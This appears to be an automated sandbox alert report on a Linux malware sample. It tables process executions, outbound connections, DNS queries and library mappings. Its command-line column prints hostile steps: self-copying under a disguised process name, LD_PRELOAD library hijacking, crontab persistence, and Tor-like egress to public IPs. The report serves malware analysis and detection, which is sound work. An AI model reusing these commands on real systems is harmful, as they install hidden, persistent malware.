## execve — 14 alerts

| utc_time | task_name | task_pid | command_line | evidence |
|---|---|---|---|---|
| 2024-11-06T21:19:26.872198733Z | sample.bin | 2870 | /tmp/sample.bin | exec_from_tmp |
| 2024-11-06T21:19:26.872542945Z | sh | 2879 | /bin/sh -c PATH=/tmp:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin;nohup /tmp/sample.bin >/dev/null 2>/dev/null & exit | exec_from_tmp |
| 2024-11-06T21:19:26.872749862Z | sample.bin | 2880 | /tmp/sample.bin | exec_from_tmp |
| 2024-11-06T21:19:27.074737974Z | sh | 2889 | /bin/sh -c cp /proc/2880/exe /tmp/.perf.c/oom_reaper && chmod +x /tmp/.perf.c/oom_reaper | exec_from_tmp |
| 2024-11-06T21:19:27.076800987Z | sh | 2892 | /bin/sh -c PATH=/tmp/.perf.c:/tmp:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin;oom_reaper -d & | exec_from_tmp |
| 2024-11-06T21:19:31.161639913Z | sh | 2947 | /bin/sh -c touch /tmp/lgcdm /tmp/d.xdiag-0;unset AAZHDE;LD_PRELOAD=/tmp/libgcwrap.so LGCEXTR=1 ls -la /tmp > /tmp/lgctr 2>&1;rm -f /tmp/d.xdiag-0 /tmp/lgcdm /tmp/libgcwrap.so | exec_from_tmp |
| 2024-11-06T21:19:31.164044199Z | sh | 2951 | /bin/sh -c LD_PRELOAD=/tmp/libgcwrap.so sh -c 'echo BAQLznamq9t08rtq7O5LDzm0K5nqROAs\|cat > /tmp/lgctr2 2>&1' | exec_from_tmp |
| 2024-11-06T21:19:32.485178063Z | sh | 3076 | sh -c rm -f /tmp/.xdiag/tordata/torrc-* 2>/dev/null | exec_from_tmp |
| 2024-11-06T21:19:41.492399962Z | sh | 3109 | /bin/sh -c (crontab -l\|grep -v -e perfcc -e /tmp/.perf;echo '11 * * * * /root/.config/cron/perfcc')\|crontab - | exec_from_tmp |
| 2024-11-06T21:19:51.385953502Z | sh | 3147 | /bin/sh -c PATH=/tmp/.perf.c:$PATH;export AAPCRK=c1cH3IVckE39;nohup perfctl >/dev/null 2>/dev/null & exit | exec_from_tmp |
| 2024-11-06T21:19:51.804408341Z | sh | 3164 | /bin/sh -c (crontab -l\|grep -v -e perfcc -e /tmp/.perf;echo '11 * * * * /root/.config/cron/perfcc')\|crontab - | exec_from_tmp |
| 2024-11-06T21:20:01.919319870Z | sh | 3203 | /bin/sh -c (crontab -l\|grep -v -e perfcc -e /tmp/.perf;echo '11 * * * * /root/.config/cron/perfcc')\|crontab - | exec_from_tmp |
| 2024-11-06T21:20:11.953441893Z | sh | 3245 | /bin/sh -c (crontab -l\|grep -v -e perfcc -e /tmp/.perf;echo '11 * * * * /root/.config/cron/perfcc')\|crontab - | exec_from_tmp |
| 2024-11-06T21:20:22.101240280Z | sh | 3287 | /bin/sh -c (crontab -l\|grep -v -e perfcc -e /tmp/.perf;echo '11 * * * * /root/.config/cron/perfcc')\|crontab - | exec_from_tmp |

## file_create — 0 alerts


## connect — 10 alerts

| utc_time | task_name | task_pid | command_line | src_ip | dst_ip | dst_port | dst_public | fqdn | evidence |
|---|---|---|---|---|---|---|---|---|---|
| 2024-11-06T21:19:32.589568126Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 109.70.100.4 | 443 | True |  | public_egress |
| 2024-11-06T21:19:33.506342262Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 163.172.194.53 | 9001 | True |  | public_egress |
| 2024-11-06T21:19:35.545627209Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | True |  | public_egress |
| 2024-11-06T21:19:36.964964493Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 204.10.194.74 | 443 | True |  | public_egress |
| 2024-11-06T21:19:36.965080632Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 5.252.178.224 | 9001 | True |  | public_egress |
| 2024-11-06T21:19:41.492177085Z | oom_reaper | 2897 | oom_reaper -d | 10.0.2.15 | 172.67.74.152 | 9 | True | api.ipify.org | public_egress |
| 2024-11-06T21:19:41.492190162Z | oom_reaper | 2897 | oom_reaper -d | 10.0.2.15 | 104.26.12.205 | 9 | True | api.ipify.org | public_egress |
| 2024-11-06T21:19:41.492226388Z | oom_reaper | 2897 | oom_reaper -d | 10.0.2.15 | 104.26.13.205 | 9 | True | api.ipify.org | public_egress |
| 2024-11-06T21:19:44.498414102Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 204.10.194.74 | 443 | True |  | public_egress |
| 2024-11-06T21:19:45.683687296Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 5.252.178.224 | 9001 | True |  | public_egress |

## send_data — 807 alerts

| utc_time | task_name | task_pid | command_line | src_ip | dst_ip | dst_port | data_size | data_entropy | dst_public | fqdn | evidence |
|---|---|---|---|---|---|---|---|---|---|---|---|
| 2024-11-06T21:19:32.590913297Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 109.70.100.4 | 443 | 333 | 6.239322 | True |  | public_egress |
| 2024-11-06T21:19:32.590945428Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 109.70.100.4 | 443 | 80 | 5.8874946 | True |  | public_egress |
| 2024-11-06T21:19:32.691883846Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 109.70.100.4 | 443 | 33 | 4.983789 | True |  | public_egress |
| 2024-11-06T21:19:32.793150236Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 109.70.100.4 | 443 | 1050 | 7.8216376 | True |  | public_egress |
| 2024-11-06T21:19:32.793334479Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 109.70.100.4 | 443 | 1050 | 7.808432 | True |  | public_egress |
| 2024-11-06T21:19:35.545771151Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | 320 | 6.056447 | True |  | public_egress |
| 2024-11-06T21:19:35.646899020Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | 80 | 6.0219326 | True |  | public_egress |
| 2024-11-06T21:19:35.646934726Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | 33 | 4.983789 | True |  | public_egress |
| 2024-11-06T21:19:35.748626600Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | 1050 | 7.822817 | True |  | public_egress |
| 2024-11-06T21:19:35.748757986Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | 1050 | 7.8296566 | True |  | public_egress |
| 2024-11-06T21:19:35.950584009Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | 536 | 7.635043 | True |  | public_egress |
| 2024-11-06T21:19:35.950689079Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | 1050 | 7.8264523 | True |  | public_egress |
| 2024-11-06T21:19:35.950737622Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | 536 | 7.5878587 | True |  | public_egress |
| 2024-11-06T21:19:36.052386202Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | 1050 | 7.8228946 | True |  | public_egress |
| 2024-11-06T21:19:36.052563392Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | 2078 | 7.9162374 | True |  | public_egress |
| 2024-11-06T21:19:36.052647991Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | 1050 | 7.7839613 | True |  | public_egress |
| 2024-11-06T21:19:36.052697625Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | 3620 | 7.9479365 | True |  | public_egress |
| 2024-11-06T21:19:36.052834172Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | 1564 | 7.879569 | True |  | public_egress |
| 2024-11-06T21:19:36.153490585Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | 1050 | 7.815964 | True |  | public_egress |
| 2024-11-06T21:19:36.153584016Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | 536 | 7.599667 | True |  | public_egress |
| 2024-11-06T21:19:36.153658120Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | 1050 | 7.8066416 | True |  | public_egress |
| 2024-11-06T21:19:36.153719701Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | 2078 | 7.8957324 | True |  | public_egress |
| 2024-11-06T21:19:36.153748952Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | 2592 | 7.931509 | True |  | public_egress |
| 2024-11-06T21:19:36.153927068Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | 536 | 7.5957923 | True |  | public_egress |
| 2024-11-06T21:19:36.153970950Z | oom_reaper | 2896 | oom_reaper -d | 10.0.2.15 | 188.138.112.60 | 1521 | 1050 | 7.8051157 | True |  | public_egress |
… and 782 more alerts not shown

## dns_query — 4 alerts

| utc_time | task_name | task_pid | command_line | query | response | dns_server_ip | evidence |
|---|---|---|---|---|---|---|---|
| 2024-11-06T21:19:26.871566058Z | sudo | 2869 | sudo -u root /tmp/sample.bin | kunai-sandbox |  | 10.0.2.3 | non_standard_dns_server |
| 2024-11-06T21:19:26.871607775Z | sudo | 2869 | sudo -u root /tmp/sample.bin | kunai-sandbox |  | 10.0.2.3 | non_standard_dns_server |
| 2024-11-06T21:19:41.492055491Z | oom_reaper | 2897 | oom_reaper -d | api.ipify.org |  | 10.0.2.3 | non_standard_dns_server |
| 2024-11-06T21:19:41.492112311Z | oom_reaper | 2897 | oom_reaper -d | api.ipify.org | 172.67.74.152;104.26.12.205;104.26.13.205 | 10.0.2.3 | non_standard_dns_server |

## kill — 0 alerts


## bpf_prog_load — 0 alerts


## mmap_exec — 3 alerts

| utc_time | task_name | task_pid | command_line | mapped_path | evidence |
|---|---|---|---|---|---|
| 2024-11-06T21:19:31.162671558Z | ls | 2949 | ls -la /tmp | /tmp/libgcwrap.so | mmap_exec_suspicious |
| 2024-11-06T21:19:31.288902068Z | sh | 2952 | sh -c echo BAQLznamq9t08rtq7O5LDzm0K5nqROAs\|cat > /tmp/lgctr2 2>&1 | /tmp/libgcwrap.so | mmap_exec_suspicious |
| 2024-11-06T21:19:31.289099137Z | cat | 2954 | cat | /tmp/libgcwrap.so | mmap_exec_suspicious |

## prctl — 0 alerts


## ioc — 0 alerts


## Summary — IP, ports and downloads

### Detected IPs / ports
| IP | Port | Connections |
|---|---|---|
| 5.252.178.224 | 9001 | 480 |
| 204.10.194.74 | 443 | 302 |
| 188.138.112.60 | 1521 | 24 |
| 109.70.100.4 | 443 | 6 |
| 163.172.194.53 | 9001 | 1 |
| 172.67.74.152 | 9 | 1 |
| 104.26.12.205 | 9 | 1 |
| 104.26.13.205 | 9 | 1 |
| 162.159.200.1 | 123 | 1 |

### Download URLs
_No download URL detected in the commands._

### Dropped / persistent files
_No suspicious dropped file._

